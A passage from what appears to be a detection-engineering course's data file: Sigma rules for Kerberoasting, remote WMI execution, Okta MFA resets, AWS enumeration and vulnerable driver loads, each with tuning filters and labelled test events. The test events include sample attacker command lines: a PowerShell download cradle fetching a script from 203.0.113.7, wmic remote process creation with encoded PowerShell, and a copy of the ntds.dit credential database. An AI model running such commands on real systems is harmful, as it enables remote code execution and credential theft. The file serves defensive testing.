  {"_expect": false, "_note": "A user requests an AES ticket for the SQL service account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_sql", "TargetUserName": "amoss@CONTOSO.COM", "TicketEncryptionType": "0x12", "TicketOptions": "0x40810000", "IpAddress": "::ffff:192.0.2.51"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`filter-on-the-service`,text:`Filter on the service`},title:`Kerberoasting with RC4 tickets`,rule:`title: Kerberoasting with RC4 tickets
id: f82e82a4-3f99-4218-918c-fb310f88a757
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    Status: '0x0'
    TicketEncryptionType: '0x17'
  filter_main_machine:
    ServiceName|endswith: '$'
  filter_main_krbtgt:
    ServiceName: krbtgt
  condition: selection and not 1 of filter_main_*
level: medium
`,pipelines:[],filters:[`title: ERP middleware still uses RC4
logsource:
  product: windows
  service: security
filter:
  rules:
    - f82e82a4-3f99-4218-918c-fb310f88a757 # Kerberoasting with RC4 tickets
  selection:
    ServiceName: svc_erplegacy
    IpAddress: '::ffff:192.0.2.60'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker logged on as jsmith requests an RC4 ticket for the SQL service account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_sql", "TargetUserName": "jsmith@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "A user opens a share on a file server whose computer account still allows RC4", "EventID": 4769, "Status": "0x0", "ServiceName": "FS01$", "TargetUserName": "amoss@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": false, "_note": "A user renews an RC4 ticket-granting ticket with krbtgt", "EventID": 4769, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "amoss@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x60810010", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": true, "_note": "An attacker running as SYSTEM on WS05 requests an RC4 ticket for the backup service account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_backup", "TargetUserName": "WS05$@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:198.51.100.41"},
  {"_expect": false, "_note": "The ERP middleware host requests its usual RC4 ticket for the legacy ERP account", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_erplegacy", "TargetUserName": "ERPAPP01$@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:192.0.2.60"},
  {"_expect": true, "_note": "An attacker requests an RC4 ticket for the legacy ERP account from a workstation", "EventID": 4769, "Status": "0x0", "ServiceName": "svc_erplegacy", "TargetUserName": "jsmith@CONTOSO.COM", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "IpAddress": "::ffff:198.51.100.40"}
]
`}],"deeper/wmi-execution":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Remote WMI process creation`,rule:`title: Remote WMI process creation
logsource:
  product: windows
  category: process_creation
detection:
  selection_target:
    ParentImage: 'C:\\Windows\\System32\\wbem\\WmiPrvSE.exe'
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
  selection_source:
    Image|endswith: '\\WMIC.exe'
    CommandLine|contains|all:
      - '/node:'
      - 'call create'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs whoami through Impacket wmiexec", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /Q /c whoami 1> \\\\\\\\127.0.0.1\\\\ADMIN$\\\\__1734523811.27 2>&1", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker's command reaches the target through the 32-bit WMI provider host", "ParentImage": "C:\\\\Windows\\\\SysWOW64\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /Q /c net group \\"domain admins\\" /domain 1> \\\\\\\\127.0.0.1\\\\ADMIN$\\\\__1734523840.91 2>&1", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a hyphen switch", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic -node:192.0.2.25 process call create \\"powershell.exe -nop -w hidden -enc SQBFAFgA\\"", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a slash switch", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.25 process call create \\"cmd.exe /c copy \\\\\\\\192.0.2.25\\\\c$\\\\Windows\\\\NTDS\\\\ntds.dit C:\\\\Users\\\\Public\\\\\\"", "User": "CONTOSO\\\\jsmith"},
  {"_expect": false, "_note": "A helpdesk engineer lists installed software on a remote laptop with wmic", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.40 product get name,version", "User": "CONTOSO\\\\helpdesk1"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`two-modifiers`,text:`Two modifiers`},title:`Remote WMI process creation`,rule:`title: Remote WMI process creation
id: 9c4a7e21-5d8b-4f36-b2a0-1e7f3c9d6a58
logsource:
  product: windows
  category: process_creation
detection:
  selection_target_parent:
    ParentImage|endswith: '\\WmiPrvSE.exe'
  selection_target_child:
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
      - '\\pwsh.exe'
  selection_source_img:
    - Image|endswith: '\\WMIC.exe'
    - OriginalFileName: 'wmic.exe'
  selection_source_node:
    CommandLine|windash|contains: '-node:'
  selection_source_create:
    CommandLine|contains: 'call create'
  filter_main_localhost:
    CommandLine|contains:
      - 'localhost'
      - '127.0.0.1'
  condition: >
    all of selection_target_* or
    (all of selection_source_* and not filter_main_localhost)
level: high
`,pipelines:[],filters:[`title: Contoso inventory agent over WMI
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9c4a7e21-5d8b-4f36-b2a0-1e7f3c9d6a58 # Remote WMI process creation
  selection:
    User: 'CONTOSO\\svc_inventory'
    CommandLine|endswith: '-File "C:\\Program Files\\Contoso\\Inventory\\collect.ps1"'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs whoami through Impacket wmiexec", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /Q /c whoami 1> \\\\\\\\127.0.0.1\\\\ADMIN$\\\\__1734523811.27 2>&1", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker's command reaches the target through the 32-bit WMI provider host", "ParentImage": "C:\\\\Windows\\\\SysWOW64\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /Q /c net group \\"domain admins\\" /domain 1> \\\\\\\\127.0.0.1\\\\ADMIN$\\\\__1734523840.91 2>&1", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a hyphen switch", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic -node:192.0.2.25 process call create \\"powershell.exe -nop -w hidden -enc SQBFAFgA\\"", "User": "CONTOSO\\\\jsmith"},
  {"_expect": true, "_note": "An attacker starts a process on a file server with wmic and a slash switch", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.25 process call create \\"cmd.exe /c copy \\\\\\\\192.0.2.25\\\\c$\\\\Windows\\\\NTDS\\\\ntds.dit C:\\\\Users\\\\Public\\\\\\"", "User": "CONTOSO\\\\jsmith"},
  {"_expect": false, "_note": "A helpdesk engineer lists installed software on a remote laptop with wmic", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic /node:192.0.2.40 product get name,version", "User": "CONTOSO\\\\helpdesk1"},
  {"_expect": false, "_note": "The Contoso inventory agent runs its collection script on a workstation over WMI", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \\"C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\collect.ps1\\"", "User": "CONTOSO\\\\svc_inventory"},
  {"_expect": true, "_note": "An attacker who stole the inventory account runs a download cradle through WMI", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -nop -c iex(iwr http://203.0.113.7/a.ps1)", "User": "CONTOSO\\\\svc_inventory"}
]
`}],"deeper/saas-hunting":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`resetting-a-users-mfa`,text:`Resetting a user’s MFA`},title:`Okta MFA reset or deactivated`,rule:`title: Okta MFA reset or deactivated
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - user.mfa.factor.deactivate
      - user.mfa.factor.reset_all
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Okta in Splunk
priority: 100
transformations:
  - id: okta_sourcetype
    type: add_condition
    conditions:
      sourcetype: OktaIM2:log
`,target:`splunk`},{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
      actor.alternateId: user.name
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`],events:`[
  {"_expect": true, "_note": "The helpdesk account removes a user's MFA factor", "eventType": "user.mfa.factor.deactivate", "actor": {"alternateId": "helpdesk@example.com"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "Alice starts a normal sign-in session", "eventType": "user.session.start", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}}
]
`}],"deeper/identity-grouping":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AWS discovery or denied call`,rule:`title: AWS discovery or denied call
id: 6f1c2a4e-8b3d-4c7a-9e51-2d4b7a8c0f13
name: aws_discovery_or_denied
logsource:
  product: aws
  service: cloudtrail
detection:
  discovery:
    eventName|startswith:
      - 'List'
      - 'Describe'
  whoami:
    eventName: 'GetCallerIdentity'
  denied:
    errorCode:
      - 'AccessDenied'
      - 'AccessDeniedException'
      - 'Client.UnauthorizedOperation'
  filter_main_service:
    userIdentity.type: 'AWSService'
  condition: (discovery or whoami or denied) and not filter_main_service
level: informational
---
title: AWS enumeration from one source
correlation:
  type: value_count
  rules:
    - aws_discovery_or_denied
  group-by:
    - sourceIPAddress
  timespan: 5m
  condition:
    field: eventName
    gte: 10
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`sqlite`],events:`[
  {"_expect": true, "_note": "whoami", "eventSource": "sts.amazonaws.com", "eventName": "GetCallerIdentity", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "203.0.113.21"},
  {"_expect": true, "_note": "list buckets", "eventSource": "s3.amazonaws.com", "eventName": "ListBuckets", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "203.0.113.37"},
  {"_expect": true, "_note": "describe instances", "eventSource": "ec2.amazonaws.com", "eventName": "DescribeInstances", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "198.51.100.4"},
  {"_expect": true, "_note": "denied write", "eventSource": "iam.amazonaws.com", "eventName": "CreateUser", "errorCode": "AccessDenied", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "198.51.100.77"},
  {"_expect": false, "_note": "AWS service", "eventSource": "kms.amazonaws.com", "eventName": "ListAliases", "userIdentity": {"type": "AWSService", "invokedBy": "cloudtrail.amazonaws.com"}, "sourceIPAddress": "cloudtrail.amazonaws.com"},
  {"_expect": false, "_note": "ordinary write", "eventSource": "s3.amazonaws.com", "eventName": "PutObject", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "192.0.2.44"}
]
`,replay:`[
  {"note": "One key makes twelve different calls from twelve addresses in 22 seconds", "alert": true, "every": "2s", "events": [
    {"eventName": "GetCallerIdentity", "sourceIPAddress": "203.0.113.21", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListBuckets", "sourceIPAddress": "203.0.113.22", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeInstances", "sourceIPAddress": "203.0.113.23", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListUsers", "sourceIPAddress": "203.0.113.24", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListRoles", "sourceIPAddress": "203.0.113.25", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListFunctions", "sourceIPAddress": "203.0.113.26", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeDBInstances", "sourceIPAddress": "203.0.113.27", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListSecrets", "sourceIPAddress": "203.0.113.28", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeVpcs", "sourceIPAddress": "203.0.113.29", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListKeys", "sourceIPAddress": "203.0.113.30", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListClusters", "sourceIPAddress": "203.0.113.31", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeSnapshots", "sourceIPAddress": "203.0.113.32", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}}
  ]},
  {"note": "A deploy job lists the same bucket forty times", "alert": false, "every": "2s", "events": [
    {"_times": 40, "eventName": "ListObjects", "sourceIPAddress": "192.0.2.44", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`AWS discovery or denied call`,rule:`title: AWS discovery or denied call
id: 6f1c2a4e-8b3d-4c7a-9e51-2d4b7a8c0f13
name: aws_discovery_or_denied
logsource:
  product: aws
  service: cloudtrail
detection:
  discovery:
    eventName|startswith:
      - 'List'
      - 'Describe'
  whoami:
    eventName: 'GetCallerIdentity'
  denied:
    errorCode:
      - 'AccessDenied'
      - 'AccessDeniedException'
      - 'Client.UnauthorizedOperation'
  filter_main_service:
    userIdentity.type: 'AWSService'
  condition: (discovery or whoami or denied) and not filter_main_service
level: informational
---
title: AWS enumeration by one identity
correlation:
  type: value_count
  rules:
    - aws_discovery_or_denied
  group-by:
    - userIdentity.arn
  timespan: 5m
  condition:
    field: eventName
    gte: 10
level: high
`,pipelines:[],filters:[`title: Scheduled security audit role
logsource:
  product: aws
  service: cloudtrail
filter:
  rules:
    - 6f1c2a4e-8b3d-4c7a-9e51-2d4b7a8c0f13 # AWS discovery or denied call
  selection:
    userIdentity.sessionContext.sessionIssuer.arn: 'arn:aws:iam::111122223333:role/SecurityAudit'
    sourceIPAddress|cidr: '192.0.2.0/24'
  condition: not selection
`],targets:[`splunk`,`esql`,`sqlite`],events:`[
  {"_expect": true, "_note": "whoami", "eventSource": "sts.amazonaws.com", "eventName": "GetCallerIdentity", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "203.0.113.21"},
  {"_expect": true, "_note": "list buckets", "eventSource": "s3.amazonaws.com", "eventName": "ListBuckets", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "203.0.113.37"},
  {"_expect": true, "_note": "denied write", "eventSource": "iam.amazonaws.com", "eventName": "CreateUser", "errorCode": "AccessDenied", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy", "accessKeyId": "AKIAIOSFODNN7EXAMPLE"}, "sourceIPAddress": "198.51.100.77"},
  {"_expect": false, "_note": "audit role", "eventSource": "iam.amazonaws.com", "eventName": "ListUsers", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}, "sourceIPAddress": "192.0.2.15"},
  {"_expect": true, "_note": "stolen audit session", "eventSource": "iam.amazonaws.com", "eventName": "ListUsers", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"type": "Role", "arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}, "sourceIPAddress": "203.0.113.90"},
  {"_expect": false, "_note": "AWS service", "eventSource": "kms.amazonaws.com", "eventName": "ListAliases", "userIdentity": {"type": "AWSService", "invokedBy": "cloudtrail.amazonaws.com"}, "sourceIPAddress": "cloudtrail.amazonaws.com"}
]
`,replay:`[
  {"note": "One key makes twelve different calls from twelve addresses in 22 seconds", "alert": true, "every": "2s", "events": [
    {"eventName": "GetCallerIdentity", "sourceIPAddress": "203.0.113.21", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListBuckets", "sourceIPAddress": "203.0.113.22", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeInstances", "sourceIPAddress": "203.0.113.23", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListUsers", "sourceIPAddress": "203.0.113.24", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListRoles", "sourceIPAddress": "203.0.113.25", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListFunctions", "sourceIPAddress": "203.0.113.26", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeDBInstances", "sourceIPAddress": "203.0.113.27", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListSecrets", "sourceIPAddress": "203.0.113.28", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeVpcs", "sourceIPAddress": "203.0.113.29", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListKeys", "sourceIPAddress": "203.0.113.30", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "ListClusters", "sourceIPAddress": "203.0.113.31", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}},
    {"eventName": "DescribeSnapshots", "sourceIPAddress": "203.0.113.32", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}}
  ]},
  {"note": "A deploy job lists the same bucket forty times", "alert": false, "every": "2s", "events": [
    {"_times": 40, "eventName": "ListObjects", "sourceIPAddress": "192.0.2.44", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}}
  ]},
  {"note": "The audit role enumerates from its own network", "alert": false, "every": "2s", "events": [
    {"eventName": "GetCallerIdentity", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListBuckets", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "DescribeInstances", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListUsers", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListRoles", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListFunctions", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "DescribeDBInstances", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListSecrets", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "DescribeVpcs", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListKeys", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "ListClusters", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}},
    {"eventName": "DescribeSnapshots", "sourceIPAddress": "192.0.2.15", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:sts::111122223333:assumed-role/SecurityAudit/prowler", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/SecurityAudit"}}}}
  ]}
]
`}],"deeper/byovd":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Vulnerable driver loaded`,rule:`title: Vulnerable driver loaded
logsource:
  product: windows
  category: driver_load
detection:
  selection:
    ImageLoaded|endswith:
      - '\\RTCore64.sys'
      - '\\dbutil_2_3.sys'
      - '\\gdrv.sys'
      - '\\procexp.sys'
      - '\\iqvw64e.sys'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator loads MSI Afterburner's driver from the temp folder", "ImageLoaded": "C:\\\\Windows\\\\Temp\\\\RTCore64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "The same driver renamed to look like a Windows security filter", "ImageLoaded": "C:\\\\Windows\\\\Temp\\\\mssecflt64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "A driver not on any list, loaded from a user profile", "ImageLoaded": "C:\\\\Users\\\\Public\\\\Libraries\\\\hwmon.sys", "Hashes": "MD5=0f1e2d3c4b5a69788796a5b4c3d2e1f0", "Signed": "true", "Signature": "Example Hardware Co.", "SignatureStatus": "Valid"},
  {"_expect": false, "_note": "Windows loads the network driver at boot", "ImageLoaded": "C:\\\\Windows\\\\System32\\\\drivers\\\\ndis.sys", "Hashes": "MD5=8f0b1a7c6d5e4f3a2b1c0d9e8f7a6b5c", "Signed": "true", "Signature": "Microsoft Windows", "SignatureStatus": "Valid"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Vulnerable or out-of-place driver loaded`,rule:`title: Vulnerable or out-of-place driver loaded
id: 2f7a4c18-9e3b-4d65-a0c7-5b8e1d6f3a29
logsource:
  product: windows
  category: driver_load
detection:
  selection_known_vulnerable:
    Hashes|contains:
      - 'MD5=2d8e4f38b36c334d0a32a7324832501d'
  selection_writable_path:
    ImageLoaded|contains:
      - '\\Windows\\Temp\\'
      - '\\Users\\'
      - '\\ProgramData\\'
      - '\\AppData\\'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso hardware flashing driver
logsource:
  product: windows
  category: driver_load
filter:
  rules:
    - 2f7a4c18-9e3b-4d65-a0c7-5b8e1d6f3a29 # Vulnerable or out-of-place driver loaded
  selection:
    ImageLoaded: 'C:\\ProgramData\\ExampleHW\\flash64.sys'
    Signature: 'Example Hardware Co.'
    SignatureStatus: 'Valid'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator loads MSI Afterburner's driver from the temp folder", "ImageLoaded": "C:\\\\Windows\\\\Temp\\\\RTCore64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "The same driver renamed to look like a Windows security filter", "ImageLoaded": "C:\\\\Windows\\\\Temp\\\\mssecflt64.sys", "Hashes": "MD5=2d8e4f38b36c334d0a32a7324832501d", "Signed": "true", "Signature": "Micro-Star Int'l Co. Ltd.", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "A driver not on any list, loaded from a user profile", "ImageLoaded": "C:\\\\Users\\\\Public\\\\Libraries\\\\hwmon.sys", "Hashes": "MD5=0f1e2d3c4b5a69788796a5b4c3d2e1f0", "Signed": "true", "Signature": "Example Hardware Co.", "SignatureStatus": "Valid"},
